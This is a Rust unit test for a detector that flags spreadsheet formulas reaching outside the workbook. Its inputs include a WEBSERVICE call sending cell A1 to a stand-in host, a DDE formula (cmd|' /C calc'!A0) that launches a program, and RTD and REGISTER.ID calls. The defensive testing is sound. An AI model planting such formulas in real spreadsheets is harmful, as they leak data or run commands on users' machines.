use super::*;

/// `TRAME-IO-106`: a call past the workbook, a dynamic data exchange and a
/// link to another workbook each reach out. A string that names one, a table
/// column and a plain call stay inside.
#[test]
fn a_formula_that_reaches_past_the_workbook_is_named() {
    for formula in [
        "WEBSERVICE(\"https://x.example/?\"&A1)",
        "_xlfn.WEBSERVICE(A1)",
        "1+rtd(\"srv\",,\"x\")",
        "cmd|' /C calc'!A0",
        "[1]Sheet1!A1+1",
        "REGISTER.ID(\"a\",\"b\")",
    ] {
        assert!(reaches_out(formula), "{formula}");
    }
    for formula in [
        "CONCAT(\"WEBSERVICE(\",A1)",
        "SUM(Table1[Col])",
        "FOOBAR(A1)+1",
        "_xlfn.LAMBDA(x,x+1)(A2)",
    ] {
        assert!(!reaches_out(formula), "{formula}");
    }
}
